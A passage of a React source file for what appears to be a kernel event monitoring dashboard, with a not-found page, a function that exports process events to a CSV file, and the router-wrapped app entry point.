            <span>Investigation workflow</span>
          </div>
        </Panel>
      </div>
    </div>
  );
}

function NotFound() {
  return (
    <div className="page-content">
      <h1>Page not found</h1>
      <NavLink to="/">Return to dashboard</NavLink>
    </div>
  );
}

function downloadCSV(rows) {
  const cols = [
    "id",
    "timestamp",
    "event_type",
    "pid",
    "ppid",
    "uid",
    "comm",
    "details",
    "source"
  ];

  const csv = [
    cols.join(","),
    ...rows.map((r) =>
      cols
        .map(
          (k) =>
            `"${String(r[k] ?? "").replaceAll('"', '""')}"`
        )
        .join(",")
    )
  ].join("\n");

  const url = URL.createObjectURL(
    new Blob([csv], { type: "text/csv" })
  );

  const a = document.createElement("a");

  a.href = url;
  a.download = "kernelguard-events.csv";
  a.click();

  URL.revokeObjectURL(url);
}

export default function App() {
  return (
    <BrowserRouter>
      <AppShell />
    </BrowserRouter>
  );
}
